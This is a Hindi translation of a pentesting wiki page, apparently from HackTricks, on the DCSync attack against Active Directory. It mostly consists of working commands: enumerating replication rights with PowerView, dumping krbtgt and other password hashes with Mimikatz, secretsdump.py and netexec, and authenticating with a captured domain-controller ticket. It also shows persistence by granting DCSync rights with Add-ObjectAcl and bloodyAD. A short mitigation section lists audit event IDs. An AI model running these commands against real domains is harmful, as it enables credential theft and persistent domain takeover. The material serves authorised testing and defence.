# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

**DCSync** अनुमति से डोमेन पर ही ये अनुमतियाँ प्राप्त होती हैं: **DS-Replication-Get-Changes**, **Replicating Directory Changes All** और **Replicating Directory Changes In Filtered Set**।<sup>[[3]](#references)</sup>

**DCSync के बारे में महत्वपूर्ण नोट:**

- **DCSync हमला, डोमेन कंट्रोलर के व्यवहार का अनुकरण करता है और Directory Replication Service Remote Protocol (MS-DRSR) का उपयोग करके अन्य डोमेन कंट्रोलरों से जानकारी की प्रतिकृति बनाने का अनुरोध करता है।** चूँकि MS-DRSR, Active Directory का एक वैध और आवश्यक फ़ंक्शन है, इसलिए इसे बंद या अक्षम नहीं किया जा सकता।
- डिफ़ॉल्ट रूप से, केवल **Domain Admins, Enterprise Admins, Administrators और Domain Controllers** समूहों के पास आवश्यक विशेषाधिकार होते हैं।
- व्यवहार में, **पूर्ण DCSync** के लिए डोमेन नेमिंग कॉन्टेक्स्ट पर **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** आवश्यक हैं। `DS-Replication-Get-Changes-In-Filtered-Set` को अक्सर इनके साथ सौंपा जाता है, लेकिन अकेले यह, पूर्ण krbtgt डंप की तुलना में **गोपनीय / RODC-फ़िल्टर किए गए एट्रिब्यूट** (उदाहरण के लिए, पुराने LAPS-शैली के सीक्रेट) सिंक करने के लिए अधिक प्रासंगिक है।<sup>[[2]](#references)</sup>
- यदि किसी खाते के पासवर्ड रिवर्सिबल एन्क्रिप्शन के साथ संग्रहीत हैं, तो Mimikatz में पासवर्ड को स्पष्ट टेक्स्ट में दिखाने का विकल्प उपलब्ध है।

### <span class="translation-source-anchor" id="enumeration"></span>गणना

`powerview` का उपयोग करके जाँचें कि किन लोगों के पास ये अनुमतियाँ हैं:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

यदि आप DCSync अधिकारों वाले **गैर-डिफ़ॉल्ट प्रिंसिपल** पर ध्यान केंद्रित करना चाहते हैं, तो पहले से बने प्रतिकृति-सक्षम समूहों को फ़िल्टर करके हटाएँ और केवल अप्रत्याशित ट्रस्टियों की समीक्षा करें:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>स्थानीय रूप से एक्सप्लॉइट करें

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>दूरस्थ रूप से एक्सप्लॉइट करें

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

व्यावहारिक, सीमित-दायरे वाले उदाहरण:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>कैप्चर किए गए DC मशीन TGT (ccache) का उपयोग करके DCSync

डोमेन कंट्रोलर पर किसी सेवा की समीक्षा करते समय, उसकी स्थानीय सेवा पहचान और नेटवर्क पहचान के बीच अंतर करें। [Microsoft के दस्तावेज़ बताते हैं](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions) कि SQL Server वर्चुअल खाते (`NT SERVICE\...`) नेटवर्क संसाधनों तक होस्ट कंप्यूटर खाते के रूप में पहुँचते हैं। डोमेन कंट्रोलर पर इससे DC मशीन खाता प्रतिकृति-अधिकारों की समीक्षा के लिए प्रासंगिक हो सकता है, लेकिन केवल सेवा तक पहुँच मिल जाने से यह साबित नहीं होता कि मशीन TGT निर्यात किया जा सकता है या DCSync प्रमाणीकरण के लिए इस्तेमाल किया जा सकता है। इसे संभावित रास्ता मानने से पहले वास्तविक सेवा पहचान, आउटबाउंड प्रमाणीकरण संदर्भ, उपलब्ध टिकट या क्रेडेंशियल और प्रभावी प्रतिकृति अधिकारों की पुष्टि करें।

अनकंस्ट्रेन्ड-डेलिगेशन के एक्सपोर्ट-मोड परिदृश्यों में, आप डोमेन कंट्रोलर मशीन TGT (जैसे, `DC1$@DOMAIN`, `krbtgt@DOMAIN` के लिए) कैप्चर कर सकते हैं। फिर आप उस ccache का उपयोग DC के रूप में प्रमाणित होने और पासवर्ड के बिना DCSync करने के लिए कर सकते हैं।<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

संचालन संबंधी टिप्पणियाँ:

- DRSUAPI कॉल से पहले **Impacket का Kerberos पथ पहले SMB को छूता है**। यदि वातावरण में **SPN लक्ष्य नाम सत्यापन** लागू है, तो पूरा डंप `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user` के साथ विफल हो सकता है।
- ऐसी स्थिति में, या तो पहले लक्ष्य DC के लिए **`cifs/<dc>`** सर्विस टिकट माँगें या उस खाते के लिए **`-just-dc-user`** विकल्प अपनाएँ जिसकी आपको तुरंत आवश्यकता है।
- जब आपके पास केवल कम प्रतिकृति अधिकार हों, तब भी LDAP/DirSync-शैली की सिंकिंग **गोपनीय** या **RODC-फ़िल्टर किए गए** एट्रिब्यूट (उदाहरण के लिए, पुराने `ms-Mcs-AdmPwd`) को उजागर कर सकती है—इसके लिए पूर्ण krbtgt प्रतिकृति की आवश्यकता नहीं होती।<sup>[[2]](#references)</sup>

`-just-dc` 3 फ़ाइलें बनाता है:

- एक में **NTLM हैश** होते हैं
- एक में **Kerberos कुंजियाँ** होती हैं
- एक में NTDS से उन खातों के सादा-पाठ पासवर्ड होते हैं जिनके लिए [**प्रतिवर्ती एन्क्रिप्शन**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption) सक्षम किया गया है। प्रतिवर्ती एन्क्रिप्शन वाले उपयोगकर्ताओं को आप यहाँ से प्राप्त कर सकते हैं

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>स्थायित्व

यदि आप डोमेन एडमिन हैं, तो PowerView की मदद से ये अनुमतियाँ किसी भी उपयोगकर्ता को दे सकते हैं:<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Linux ऑपरेटर `bloodyAD` से भी यही कर सकते हैं:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

इसके बाद, आउटपुट में उन्हें ढूँढ़कर **जाँचें कि उपयोगकर्ता को ये 3 विशेषाधिकार सही ढंग से दिए गए हैं या नहीं** (आपको "ObjectType" फ़ील्ड में विशेषाधिकारों के नाम दिखाई देने चाहिए):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>बचाव

- सुरक्षा इवेंट ID 4662 (ऑब्जेक्ट के लिए ऑडिट नीति सक्षम होनी चाहिए) – किसी ऑब्जेक्ट पर एक कार्रवाई की गई<sup>[[4]](#references)</sup>
- सुरक्षा इवेंट ID 5136 (ऑब्जेक्ट के लिए ऑडिट नीति सक्षम होनी चाहिए) – डायरेक्टरी सेवा ऑब्जेक्ट में बदलाव किया गया
- सुरक्षा इवेंट ID 4670 (ऑब्जेक्ट के लिए ऑडिट नीति सक्षम होनी चाहिए) – किसी ऑब्जेक्ट की अनुमतियाँ बदली गईं
- AD ACL Scanner - ACL की रिपोर्ट बनाएँ और उनकी तुलना करें। [https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Impacket परिवर्तन लॉग](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync: Replication Get-Changes और Get-Changes-In-Filtered-Set का लाभ उठाना](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync: डोमेन कंट्रोलर से पासवर्ड हैश निकालें](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB: Delegate — SYSVOL क्रेडेंशियल → लक्षित Kerberoast → Unconstrained Delegation → DA के लिए DCSync](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
